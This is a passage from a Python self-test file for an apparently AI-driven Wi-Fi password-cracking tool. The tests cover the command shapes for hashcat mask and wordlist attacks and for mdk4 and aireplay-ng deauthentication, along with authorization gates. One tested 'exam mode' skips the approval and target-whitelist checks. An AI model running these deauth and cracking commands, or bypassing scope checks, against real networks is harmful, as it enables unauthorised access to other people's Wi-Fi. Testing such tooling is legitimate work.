                     if c and c[0] == "hashcat" and "-a" in c
                     and c[c.index("-a") + 1] == "7"]
        check("date_mask 用 -a 7 混合掩码，字母在前、日期表在后",
              any(c == "?l?l?l" for cmd in date_cmds for c in cmd))
        check("date_mask 不用 ?d×6",
              not any("?d" in x for cmd in date_cmds for x in cmd))
        dates_files = list(loop20.evidence_dir.glob("*-dates.txt"))
        check("日期表文件写出来了", len(dates_files) == 1)
        dates = dates_files[0].read_text(
            encoding="utf-8").splitlines() if dates_files else []
        check("10 年日期表共 3653 天（3 个闰年）",
              len(dates) == 3653)
        check("日期表只含真实日期：闰年 2 月 29 有，平年没有",
              "000229" in dates and "010229" not in dates
              and dates[0] == "000101" and dates[-1] == "091231")
        # 21. rules：默认不在快速通道；显式开启才进；缺文件明说。
        loop21 = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        prep(loop21)
        check("rules 默认不在快速通道里",
              "rules" not in loop21._fast_order())
        out = loop21.run()
        check("rules 默认不跑",
              "rules" not in [a["method"] for a in out["attempts"]])
        rockyou = td / "rockyou.txt"
        rockyou.write_text("password\n", encoding="utf-8")
        best64 = td / "best64.rule"
        best64.write_text(":\n", encoding="utf-8")
        loop21b = new_loop(td, {"wps": "fail", "hashcat": "fail"},
                           rules_enabled=True,
                           rockyou_path=str(rockyou),
                           best64_path=str(best64))
        prep(loop21b)
        check("显式开启后 rules 进快速通道",
              "rules" in loop21b._fast_order())
        out = loop21b.run()
        calls21 = [json.loads(line) for line in
                   (td / "fake_calls.jsonl").read_text(
                       encoding="utf-8").splitlines() if line.strip()]
        rule_cmds = [c for c in calls21
                     if c and c[0] == "hashcat" and "-r" in c]
        check("rules 命令用 rockyou + best64",
              any(str(rockyou) in cmd and str(best64) in cmd
                  for cmd in rule_cmds))
        check("显式开启后 rules 跑在握手字典之后、PMKID 之前",
              [a["method"] for a in out["attempts"]]
              == ["wps", "handshake", "rules", "pmkid"])
        # 缺词表场景必须用明确不存在的路径：Kali 上真的装有
        # /usr/share/wordlists/rockyou.txt 和 best64.rule，用默认
        # 路径时 _rules_files() 不会报“缺词表”，自检在 Kali 上
        # 就会误失败（VM 上默认路径不存在，所以只在 Kali 上现形）。
        loop21c = new_loop(td, {}, rules_enabled=True,
                           rockyou_path=str(td / "no-such-rockyou.txt"),
                           best64_path=str(td / "no-such-best64.rule"))
        prep(loop21c)
        ok, why, _ev = loop21c._attempt_rules(None)
        check("rules 缺词表时明说不跑",
              ok is False and "缺词表" in why)
        # 22. 新方法过校验：wifi 校验只认 hashcat，循环把 room_mask /
        # date_mask / rules 按 hashcat 送检——假 wifi 校验现在会拒
        # 未知动作，上面 19/20/21 的 run 全程没被校验拦下即证明
        # 映射有效；这里再单测一次 _check_chain。
        loop22 = new_loop(td, {})
        prep(loop22)
        try:
            loop22._check_chain("hashcat")
            check("hashcat 动作校验通过", True)
        except WifiAutoLoopError:
            check("hashcat 动作校验通过", False)
        # 23. 日期窗口超 8 分钟预算时跳过并明说。
        loop23 = new_loop(td, {})
        prep(loop23, date_hint="2000-2099")
        ok, why, _ev = loop23._attempt_date_mask(None)
        check("日期窗口超预算时跳过并明说",
              ok is False and "超 8 分钟预算" in why)
        # 24. 新方法仍受全部硬门约束：急停锁定、未批准、快照外
        # 目标在 room_mask / date_mask / rules 上一样拒。
        loop24 = new_loop(td, {"locked": True})
        loop24.register("20261204-0001", "tester")
        try:
            loop24.lock_target("60:CF:84:66:DE:1D", "asus3000", 6,
                               room="1401")
            check("急停锁定时带门牌号锁定一样被拒", False)
        except WifiAutoLoopError:
            check("急停锁定时带门牌号锁定一样被拒", True)
        # 25. 考试模式：只暂停注册码登记与一次批准，其余门一个不少。
        def prep_exam(loop: WifiAutoLoop, room: str = "",
                      date_hint: str = "") -> None:
            """考试模式准备：写旗标（真 exam_mode 模块 + 真底账），
            再锁定目标。没有 register / approve 两步。"""
            em = _load_module("exam_mode", "exam_mode.py", (td,))
            em.set_mode("exam", data_dir=loop.dir, actor="tester",
                        audit_dirs=AUDIT_DIRS)
            loop.lock_target("60:CF:84:66:DE:1D", "asus3000", 6,
                             room=room, date_hint=date_hint)

        loop25 = new_loop(td, {})
        em25 = _load_module("exam_mode", "exam_mode.py", (td,))
        check("默认模式是 professional",
              em25.get_mode(loop25.dir) == "professional")
        loop25e = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        prep_exam(loop25e)
        try:
            loop25e.register("20261204-0001", "tester")
            check("考试模式下登记序号被拒", False)
        except WifiAutoLoopError:
            check("考试模式下登记序号被拒", True)
        try:
            loop25e.approve("tester")
            check("考试模式下单独批准被拒", False)
        except WifiAutoLoopError:
            check("考试模式下单独批准被拒", True)
        out = loop25e.run()
        check("考试模式点开始即跑，三条方法都试过",
              [a["method"] for a in out["attempts"]]
              == ["wps", "handshake", "pmkid"]
              and out["cracked"] is False)
        check("考试模式 state serial 是 exam-mode",
              loop25e.state["serial"] == "exam-mode")
        check("考试模式批准记录 serial 是 exam-mode",
              loop25e.state["approved"]["serial"] == "exam-mode"
              and loop25e.state["approved"].get("mode") == "exam")
        recs = loop25e.log_records()
        check("考试模式锁定记录带 mode=exam",
              any(r["event"] == "lock" and r.get("mode") == "exam"
                  and r.get("serial") == "exam-mode" for r in recs))
        check("考试模式日志里绝无编造的注册码序号",
              not any(SERIAL_RE.match(str(r.get("serial", "")))
                      for r in recs))
        check("考试模式 run_done 记录带 mode=exam",
              any(r["event"] == "run_done" and r.get("mode") == "exam"
                  for r in recs))
        # 25b. 考试模式换轮（v0.4.19）：上一轮已结束，再跑一轮不被拒；
        # 换目标也能重新锁定。职业模式这两处原规则不变。
        out2 = loop25e.run()
        check("考试模式上一轮已结束，再跑一轮不被拒",
              [a["method"] for a in out2["attempts"]]
              == ["wps", "handshake", "pmkid"]
              and loop25e.state["step"] == "done")
        check("考试模式第二轮仍记 mode=exam",
              any(r["event"] == "run_done" and r.get("mode") == "exam"
                  for r in loop25e.log_records()))
        loop25e.lock_target("6C:6C:0F:5E:F0:E4", "CMCC-amca", 1)
        check("考试模式上一轮已结束，换目标能重新锁定",
              loop25e.state["target"]["bssid"] == "6C:6C:0F:5E:F0:E4"
              and loop25e.state["step"] == "lock")
        loop25p = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        prep(loop25p)
        loop25p.run()
        check("职业模式第一轮跑完 step 是 done",
              loop25p.state["step"] == "done")
        try:
            loop25p.run()
            check("职业模式再跑一轮仍说用新码", False)
        except WifiAutoLoopError as exc:
            check("职业模式再跑一轮仍说用新码", "用新码" in str(exc))
        try:
            loop25p.lock_target("6C:6C:0F:5E:F0:E4", "CMCC-amca", 1)
            check("职业模式上一轮已结束，换目标仍被拒", False)
        except WifiAutoLoopError as exc:
            check("职业模式上一轮已结束，换目标仍被拒",
                  "用新码" in str(exc))
        # 25c. 考试模式跳过白名单：仪表盘 scope_check 说不在白名单，
        # 考试模式照样锁得上（记 scope_skip）；职业模式照样被拒。
        def refuse_scope(ssid: str, bssid: str):
            return False, "不在约定目标白名单"
        loop25s = WifiAutoLoop(td / "platform-data-scope",
                                module_dirs=(td,),
                                scope_check=refuse_scope)
        em25.set_mode("exam", data_dir=loop25s.dir, actor="tester",
                      audit_dirs=AUDIT_DIRS)
        loop25s.lock_target("6C:6C:0F:5E:F0:E4", "CMCC-amca", 1)
        check("考试模式白名单外目标能锁定",
              loop25s.state["target"]["bssid"] == "6C:6C:0F:5E:F0:E4")
        check("考试模式白名单跳过记 scope_skip",
              any(r["event"] == "scope_skip"
                  for r in loop25s.log_records()))
        em25.set_mode("professional", data_dir=loop25s.dir,
                      actor="tester", audit_dirs=AUDIT_DIRS)
        loop25t = WifiAutoLoop(td / "platform-data-scope2",
                                module_dirs=(td,),
                                scope_check=refuse_scope)
        loop25t.register("20261204-0001", "tester")
        try:
            loop25t.lock_target("6C:6C:0F:5E:F0:E4", "CMCC-amca", 1)
            check("职业模式白名单外目标仍被拒", False)
        except WifiAutoLoopError as exc:
            check("职业模式白名单外目标仍被拒",
                  "仪表盘范围校验被拒" in str(exc))
        audit = _load_module("platform_audit", "platform-audit.py",
                             (td,))
        led_recs = audit.read_records(loop25e.dir / "audit_log.jsonl")
        check("模式切换记进底账（mode_switch）",
              any(r["event"] == "mode_switch"
                  and r["to_mode"] == "exam" for r in led_recs))
        check("底账链完整",
              audit.verify_chain(led_recs) is None)
        # 急停锁定在考试模式下一样全拒：先锁目标，再把急停控制
        # 文件改成锁定，再跑。
        loop25k = new_loop(td, {})
        prep_exam(loop25k)
        ctl = td / "fake_control.json"
        ctl.write_text(json.dumps({"locked": True}, ensure_ascii=False),
                       encoding="utf-8")
        try:
            loop25k.run()
            check("急停锁定时考试模式 run 被拒", False)
        except WifiAutoLoopError:
            check("急停锁定时考试模式 run 被拒", True)
        # 切回 professional 立即恢复全门：同一份数据目录上
        # reset 后锁定就要求登记。先把急停控制文件写回未锁定，
        # 否则锁定先撞上急停，测不到登记门。
        em25.set_mode("professional", data_dir=loop25e.dir,
                      actor="tester", audit_dirs=AUDIT_DIRS)
        check("切回后 get_mode 是 professional",
              em25.get_mode(loop25e.dir) == "professional")
        ctl.write_text(json.dumps({}, ensure_ascii=False),
                       encoding="utf-8")
        loop25e.reset()
        try:
            loop25e.lock_target("60:CF:84:66:DE:1D", "asus3000", 6)
            check("切回职业模式后未登记锁定被拒", False)
        except WifiAutoLoopError as exc:
            check("切回职业模式后未登记锁定被拒", "登记" in str(exc))

        # 26. mdk4 命令形状：广播 / 单站 -S / 多站 -b 文件。
        ch26 = loop._chains()
        check("mdk4 广播：d -B -c，无 -S/-b",
              ch26.mdk4_deauth_command("AA:BB:CC:DD:EE:FF", "6")
              == ["mdk4", "wlan1mon", "d", "-B", "AA:BB:CC:DD:EE:FF",
                  "-c", "6"])
        check("mdk4 单站：-S 目标 MAC",
              ch26.mdk4_deauth_command(
                  "AA:BB:CC:DD:EE:FF", "6", ["11:22:33:44:55:66"])
              == ["mdk4", "wlan1mon", "d", "-B", "AA:BB:CC:DD:EE:FF",
                  "-c", "6", "-S", "11:22:33:44:55:66"])
        try:
            ch26.mdk4_deauth_command("AA:BB:CC:DD:EE:FF", "6",
                                     ["11:22:33:44:55:66",
                                      "22:33:44:55:66:77"])
            check("mdk4 多站无文件被拒", False)
        except ValueError:
            check("mdk4 多站无文件被拒", True)
        cf26 = str(td / "deauth-clients-26.txt")
        check("mdk4 多站 -b 文件",
              ch26.mdk4_deauth_command(
                  "AA:BB:CC:DD:EE:FF", "6",
                  ["11:22:33:44:55:66", "22:33:44:55:66:77"],
                  clients_file=cf26)
              == ["mdk4", "wlan1mon", "d", "-B", "AA:BB:CC:DD:EE:FF",
                  "-c", "6", "-b", cf26])
        p26 = ch26.write_deauth_clients_file(
            ["11:22:33:44:55:66", "aa:bb:cc:dd:ee:ff"], cf26)
        check("clients 文件每行一个大写 MAC",
              Path(p26).read_text(encoding="utf-8")
              == "11:22:33:44:55:66\nAA:BB:CC:DD:EE:FF\n")
        # 27. 后端选择与回落：aireplay 多站是一站一条命令。
        check("aireplay 多站：一站一条命令",
              ch26.deauth_commands(
                  "aireplay-ng", "AA:BB:CC:DD:EE:FF", "6",
                  ["11:22:33:44:55:66", "22:33:44:55:66:77"])
              == [["aireplay-ng", "--deauth", "5", "-a",
                   "AA:BB:CC:DD:EE:FF", "-c", "11:22:33:44:55:66",
                   "--ignore-negative-one", "wlan1mon"],
                  ["aireplay-ng", "--deauth", "5", "-a",
                   "AA:BB:CC:DD:EE:FF", "-c", "22:33:44:55:66:77",
                   "--ignore-negative-one", "wlan1mon"]])
        check("aireplay 广播：一条广播命令",
              len(ch26.deauth_commands("aireplay-ng",
                                       "AA:BB:CC:DD:EE:FF", "6")) == 1)
        try:
            ch26.resolve_deauth_backend("bogus")
            check("未知后端被拒", False)
        except ValueError:
            check("未知后端被拒", True)
        loop27 = new_loop(td, {"wps": "fail", "hashcat": "fail",
                               "no_mdk4": True})
        ch27 = loop27._chains()
        check("mdk4 缺失时回落 aireplay-ng",
              ch27.resolve_deauth_backend("mdk4")[0] == "aireplay-ng"
              and "回落" in ch27.resolve_deauth_backend("mdk4")[1])
        check("auto + mdk4 缺失时选 aireplay-ng",
              ch27.resolve_deauth_backend("auto")[0] == "aireplay-ng")
        loop27b = new_loop(td, {"wps": "fail", "hashcat": "fail"})
        check("auto + mdk4 在场时选 mdk4",
              loop27b._chains().resolve_deauth_backend("auto")[0]
              == "mdk4")
        # 28. 循环握手 deauth 走配置的后端；缺失回落有记录。
        loop28 = new_loop(td, {"wps": "fail", "hashcat": "fail"},
                          deauth_backend="mdk4")
        prep(loop28)
        loop28.run()
        calls28 = [json.loads(line) for line in
                   (td / "fake_calls.jsonl").read_text(
                       encoding="utf-8").splitlines() if line.strip()]
        check("循环用 mdk4 做握手 deauth",
              any(c and c[0] == "mdk4" for c in calls28))
        check("deauth 后端记进循环日志",
              any(r.get("event") == "deauth_backend"
                  and r.get("backend") == "mdk4"
                  for r in loop28.log_records()))
        loop28b = new_loop(td, {"wps": "fail", "hashcat": "fail",
                                "no_mdk4": True}, deauth_backend="mdk4")
        prep(loop28b)
        loop28b.run()
        calls28b = [json.loads(line) for line in
                    (td / "fake_calls.jsonl").read_text(
                        encoding="utf-8").splitlines() if line.strip()]
        check("mdk4 缺失时循环回落 aireplay-ng",
              any(c and c[0] == "aireplay-ng" for c in calls28b)
              and not any(c and c[0] == "mdk4" for c in calls28b))
        # 29. PMKID 结果进 state + 报告：抓到与没抓到都明说。
        check("PMKID 抓到：state 记 captured=True",
              loop28.state.get("pmkid_result", {}).get("captured") is True)
        check("PMKID 抓到：报告带出 pmkid 结果",
              loop28.state.get("report", {}).get("pmkid", {}).get(
                  "captured") is True)
        loop29 = new_loop(td, {"wps": "fail", "hashcat": "fail",
                               "no_pmkid_tools": True})
        prep(loop29)
        out29 = loop29.run()
        check("PMKID 工具缺失：state 记 captured=False",
              loop29.state.get("pmkid_result", {}).get("captured")
              is False)
        check("PMKID 工具缺失：报告带出原因",
              "工具缺失" in (out29["report"].get("pmkid") or {}).get(
                  "reason", ""))
        # 30. 特权方式：root 原样，polkit 包装，非法被拒。
        loop30 = new_loop(td, {})
        check("root 模式：特权命令原样",
              loop30._priv_cmd(["airodump-ng", "-c", "6"])
              == ["airodump-ng", "-c", "6"])
        try:
            loop30.set_deauth_backend("bogus")
            check("非法 deauth 后端被拒", False)
        except WifiAutoLoopError:
            check("非法 deauth 后端被拒", True)
        try:
            loop30.set_privilege("bogus")
            check("非法特权方式被拒", False)
        except WifiAutoLoopError:
            check("非法特权方式被拒", True)
        check("set_deauth_backend 生效",
              loop30.set_deauth_backend("mdk4") == "mdk4")
        real_geteuid = os.geteuid
        os.geteuid = lambda: 1000  # 假装非 root，测 pkexec 包装
        try:
            loop30p = new_loop(td, {"wps": "fail", "hashcat": "fail"},
                               privilege="polkit")
            prep(loop30p)
            loop30p.run()
            calls30 = [json.loads(line) for line in
                       (td / "fake_calls.jsonl").read_text(
                           encoding="utf-8").splitlines() if line.strip()]
            check("polkit 模式：特权命令走 pkexec",
                  any(c and c[0] == "pkexec" for c in calls30))
            check("polkit 模式：hashcat 不走 pkexec",
                  all(not (c and c[0] == "pkexec" and "hashcat" in c)
                      for c in calls30))
            check("polkit 模式：pkexec 带平台 action",
                  any(c and len(c) > 2 and c[1] == "--action"
                      and str(c[2]).startswith("com.apny.aitools.")
                      for c in calls30))
        finally:
            os.geteuid = real_geteuid

    print(f"自检：{passed}/{passed + failed} 通过。")
    print("未覆盖：真实 Kali 上对 asus3000 的真链执行（自检用假链，"
          "只记命令、不发包）；真 Ollama 模型调用（自检用假 AI）；"
          "多目标、7x24 无人值守、MCP。")
    return 0 if failed == 0 else 1


def main(argv: list[str] | None = None) -> int:
    args = list(sys.argv[1:] if argv is None else argv)
    if args == ["selftest"]:
        return cmd_selftest()
    print("用法：python3 wifi_auto_loop.py selftest")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
